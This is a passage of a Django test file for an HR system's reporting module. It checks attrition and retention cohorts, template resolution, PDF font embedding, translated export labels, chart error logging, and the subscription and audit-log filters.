    @classmethod
    def setUpTestData(cls):
        import report.metrics  # noqa: F401

        cls.today = date.today()
        cls.company = make_company("Cohort Corp")
        # Joined 40 days ago, left 5 days ago -> a 35-day tenure, squarely
        # inside the 90-day window.
        cls.early_leaver = make_employee(
            company=cls.company,
            email="leaver@test.horilla",
            first_name="Early",
            date_joining=cls.today - timedelta(days=40),
        )
        cls.stayer = make_employee(
            company=cls.company,
            email="stayer@test.horilla",
            first_name="Stayer",
            date_joining=cls.today - timedelta(days=40),
        )
        if apps.is_installed("offboarding"):
            make_resignation(
                employee=cls.early_leaver,
                planned_to_leave_on=cls.today - timedelta(days=5),
            )
        cls.early_leaver.is_active = False
        cls.early_leaver.save(update_fields=["is_active"])

    def setUp(self):
        clear_selected_company()

    def _filters(self):
        from report.engine import ReportFilters, resolve_period_preset

        from_date, to_date = resolve_period_preset("all_time", self.today)
        return ReportFilters(
            from_date=from_date, to_date=to_date, period_preset="all_time"
        )

    def test_90_day_attrition_counts_the_leaver(self):
        from report.registry import run_report

        payload = run_report("new-hire-90-day-attrition", self._filters())
        kpis = {str(k["label"]): k["value"] for k in payload["kpis"]}
        # The cohort has to include the inactive early leaver, so neither the
        # cohort size nor the early-exit count can be zero.
        self.assertGreaterEqual(
            kpis.get("Cohort joiners", 0), 2, f"cohort excluded the leaver: {kpis}"
        )
        self.assertGreaterEqual(
            kpis.get("Early exits", 0),
            1,
            f"early exits should count the leaver: {kpis}",
        )
        # And the headline rate must therefore be non-zero.
        self.assertNotEqual(kpis.get("90-day attrition"), "0.0%", kpis)

    def test_90_day_attrition_drilldown_lists_the_leaver(self):
        from report.registry import run_drilldown

        result = run_drilldown("new-hire-90-day-attrition", self._filters(), {})
        names = " ".join(str(r.get("employee", "")) for r in result.get("rows") or [])
        self.assertIn("Early", names, f"leaver missing from drill-down: {result}")

    def test_quality_of_hire_cohort_includes_leavers(self):
        """The denominator must not be active-filtered, or retention trends
        toward 100% no matter how many new hires leave."""
        from report.registry import run_report

        payload = run_report("quality-of-hire", self._filters())
        outcomes = {str(r["name"]): str(r["outcome"]) for r in payload["table"]["rows"]}
        leaver = next((o for n, o in outcomes.items() if n.startswith("Early")), None)
        self.assertEqual(
            leaver, "Early exit", f"the leaver is missing from the cohort: {outcomes}"
        )
        kpis = {str(k["label"]): k["value"] for k in payload["kpis"]}
        self.assertEqual(kpis["90-day retention"], "50.0%", kpis)


class TemplateShadowingTests(TestCase):
    """
    horilla/settings/base.py puts the theme filesystem loader ahead of
    app_directories, so report/templates/report/*.html could never render --
    4,165 lines of it were being maintained alongside the live theme copies
    that actually shadow them.
    """

    EXPLORERS = (
        "asset",
        "attendance",
        "employee",
        "leave",
        "payroll",
        "pms",
        "recruitment",
    )

    def test_explorer_templates_resolve_to_the_theme(self):
        """Let Django resolve them rather than reasoning about loader order."""
        from django.template.loader import get_template

        for name in self.EXPLORERS:
            with self.subTest(explorer=name):
                origin = get_template(f"report/{name}_report.html").origin.name or ""
                self.assertIn(
                    "horilla_theme",
                    origin,
                    f"{name} no longer resolves to the theme copy: {origin}",
                )


class PdfFontEmbeddingTests(TestCase):
    """
    export_pdf called pisa.CreatePDF with no link_callback, so xhtml2pdf could
    not resolve the font URI and silently fell back to Helvetica -- a base-14
    face with no glyphs outside Latin, printing non-Latin employee names as
    black boxes.
    """

    def _payload(self):
        return {
            "title": "Font Test",
            "slug": "font-test",
            "domain": "workforce",
            "period": {"from_date": "2026-01-01", "to_date": "2026-01-31"},
            "kpis": [{"label": "Headcount", "value": 2, "hint": ""}],
            "table": {
                "columns": [{"key": "name", "label": "Employee"}],
                # Devanagari is covered by the bundled Poppins face; the
                # accented Latin exercises Latin-ext.
                "rows": [{"name": "अमित शर्मा"}, {"name": "José Núñez"}],
            },
        }

    def test_pdf_embeds_a_truetype_font(self):
        from report.export import export_pdf

        response = export_pdf(self._payload(), filename="f.pdf", meta={})
        self.assertEqual(response["Content-Type"], "application/pdf")
        body = response.content
        self.assertEqual(body[:4], b"%PDF")
        # An embedded TrueType face appears as a FontFile2 stream. With the
        # base-14 fallback there is none, which is exactly the broken state.
        self.assertIn(b"FontFile2", body)

    def test_link_callback_passes_through_what_it_cannot_resolve(self):
        """An unresolvable asset must not fail the whole document."""
        from report.export import _pdf_link_callback

        for uri in (
            "https://example.test/logo.png",
            "data:image/png;base64,AAAA",
            "/static/does/not/exist.png",
        ):
            self.assertIsInstance(_pdf_link_callback(uri, ""), str)


class ExportLabelTranslationTests(TestCase):
    """
    The filter block on every export cover sheet used raw English literals, so
    it stayed English in a French or Arabic tenant while the rest of the
    document translated.
    """

    def _filters(self):
        from report.engine import ReportFilters

        return ReportFilters(
            from_date=date(2026, 1, 1),
            to_date=date(2026, 1, 31),
            period_preset="this_month",
        )

    def test_period_chip_stays_a_bare_value_under_translation(self):
        """summary_labels() used to detect the period row by comparing the
        label to the literal "Period", which a translated label would silently
        stop matching -- turning the chip into "Période: ..." in one language
        and a bare value in another."""
        from django.utils import translation

        filters = self._filters()
        for lang in ("en", "fr", "ar"):
            with self.subTest(lang=lang), translation.override(lang):
                chips = filters.summary_labels()
                self.assertTrue(chips)
                # The first chip is the period: a bare value, no "Label:".
                self.assertNotIn(":", chips[0].split("→")[0])


class ExportPolishTests(TestCase):
    """Smaller export defects: inconsistent timestamps, duplicated palettes,
    and chart failures indistinguishable from empty charts."""

    def test_local_stamp_converts_aware_datetimes(self):
        from django.utils import timezone

        from report.export import _local_stamp

        aware = timezone.now()
        self.assertEqual(
            _local_stamp(aware), timezone.localtime(aware).strftime("%Y-%m-%d %H:%M")
        )
        # Non-datetimes pass through as text rather than raising.
        self.assertEqual(_local_stamp("2026-01-01"), "2026-01-01")

    def test_chart_render_failure_is_logged_not_silent(self):
        """A failing chart returned None, which callers treat as "no data" --
        so a real failure printed "No data for the selected period"."""
        from unittest.mock import patch

        from report.chart_render import render_chart_png

        chart = {
            "id": "c1",
            "type": "bar",
            "categories": ["A", "B"],
            "series": [{"name": "n", "data": [1, 2]}],
        }
        with patch(
            "report.chart_render._bar_drawing", side_effect=RuntimeError("boom")
        ):
            with self.assertLogs("report.chart_render", level="ERROR") as logs:
                self.assertIsNone(render_chart_png(chart))
        self.assertTrue(any("Chart render failed" in line for line in logs.output))

    def test_chart_render_still_returns_none_for_empty_data(self):
        """The genuine no-data case must stay quiet."""
        from report.chart_render import render_chart_png

        self.assertIsNone(render_chart_png({"categories": [], "series": []}))


class SubscriptionListFilterTests(TestCase):
    @classmethod
    def setUpTestData(cls):
        import report.metrics  # noqa: F401

        cls.company = make_company("Sub List Corp")
        cls.admin = make_user("sublist_admin", is_superuser=True)
        make_employee(
            company=cls.company, email="sublist_admin@test.horilla", user=cls.admin
        )
        cls.recipient = make_employee(
            company=cls.company,
            email="sublist_rcpt@test.horilla",
            first_name="Zelda",
            last_name="Recipient",
        )

    def setUp(self):
        clear_selected_company()

    def _client(self):
        from django.test import Client

        client = Client()
        client.force_login(self.admin)
        session = client.session
        session["selected_company"] = "all"
        session.save()
        return client

    def _subscription(self, name, recipients=(), **overrides):
        from report.models import ReportSubscription

        defaults = {
            "report_slug": "workforce-composition",
            "name": name,
            "frequency": "weekly",
            "owner": self.admin,
        }
        defaults.update(overrides)
        subscription = ReportSubscription.objects.create(**defaults)
        subscription.recipients_employees.set(recipients)
        return subscription

    def _list(self, **params):
        from django.urls import reverse

        response = self._client().get(
            reverse("report-subscriptions-list"), params, HTTP_HX_REQUEST="true"
        )
        self.assertEqual(response.status_code, 200)
        return response.content.decode()

    def test_search_matches_name_and_recipient(self):
        self._subscription("Alpha digest")
        self._subscription("Bravo digest", recipients=[self.recipient])
        html = self._list(search="Alpha")
        self.assertIn("Alpha digest", html)
        self.assertNotIn("Bravo digest", html)
        html = self._list(search="Zelda")
        self.assertIn("Bravo digest", html)
        self.assertNotIn("Alpha digest", html)

    def test_status_filter_keeps_paused_rows_reachable(self):
        self._subscription("Live one")
        self._subscription("Sleeping one", is_active=False)
        html = self._list(status="paused", search="")
        self.assertIn("Sleeping one", html)
        self.assertNotIn("Live one", html)
        html = self._list(status="active", search="")
        self.assertIn("Live one", html)
        self.assertNotIn("Sleeping one", html)

    def test_row_actions_render_translated_confirmations(self):
        self._subscription("Alpha digest")
        html = self._list()
        self.assertIn('hx-confirm="Delete this schedule?"', html)
        self.assertIn('hx-confirm="Send this report now?"', html)
        self.assertNotIn("{% trans", html)

    def test_filter_tags_report_the_applied_search(self):
        self._subscription("Alpha digest")
        html = self._list(search="Alpha")
        self.assertIn('data-field="search"', html)


class AuditFilterPlaceholderTests(TestCase):
    def test_text_filters_have_readable_placeholders(self):
        from report.filters import ReportAuditFilter

        form = ReportAuditFilter().form
        self.assertEqual(
            form.fields["q"].widget.attrs["placeholder"], "Username Or Email"
        )
        self.assertEqual(
            form.fields["report_slug"].widget.attrs["placeholder"], "Report Slug"
        )
        self.assertNotIn("Invalid", str(form["q"]))

    def test_search_matches_report_name_user_and_action(self):
        import report.metrics  # noqa: F401
        from report.filters import ReportAuditFilter
        from report.models import ReportRunLog

        company = make_company("Audit Search Corp")
        user = make_user("audit_searcher")
        make_employee(
            company=company,
            email="audit_searcher@test.horilla",
            first_name="Zelda",
            last_name="Auditor",
            user=user,
        )
        mine = ReportRunLog.objects.create(
            report_slug="workforce-composition", action="export", user=user
        )
        other = ReportRunLog.objects.create(
            report_slug="turnover-attrition", action="view"
        )

        def found(text):
            qs = ReportAuditFilter(
                {"search": text}, queryset=ReportRunLog.objects.all()
            ).qs
            return set(qs.values_list("pk", flat=True))

        self.assertEqual(found("Zelda"), {mine.pk})
        self.assertEqual(found("audit_searcher"), {mine.pk})
        self.assertEqual(found("workforce-comp"), {mine.pk})
        self.assertEqual(found("export"), {mine.pk})
        self.assertEqual(found("view"), {other.pk})
